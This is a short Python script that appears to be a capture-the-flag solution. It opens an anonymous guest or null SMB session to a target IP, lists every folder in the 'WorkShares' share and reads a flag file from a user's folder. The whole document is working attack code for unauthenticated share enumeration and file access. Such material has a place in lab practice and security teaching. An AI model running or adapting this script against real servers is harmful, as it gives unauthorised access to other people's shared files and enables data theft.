import sys
import smbclient

ip = sys.argv[1]
# guest / null session
try:
    smbclient.register_session(ip, username="guest", password="")
except Exception:
    smbclient.register_session(ip, username="", password="")

share = r"\\%s\WorkShares" % ip
print("[*] guest session on \\\\%s\\WorkShares" % ip)
for name in smbclient.listdir(share):
    print(name + "\\")
    sub = share + "\\" + name
    try:
        for f in smbclient.listdir(sub):
            print("  " + name + "\\" + f)
    except Exception as e:
        print("  (no access)")

flagpath = share + r"\James.P\flag.txt"
with smbclient.open_file(flagpath, mode="r") as fh:
    data = fh.read().strip()
print("[+] flag: " + data)
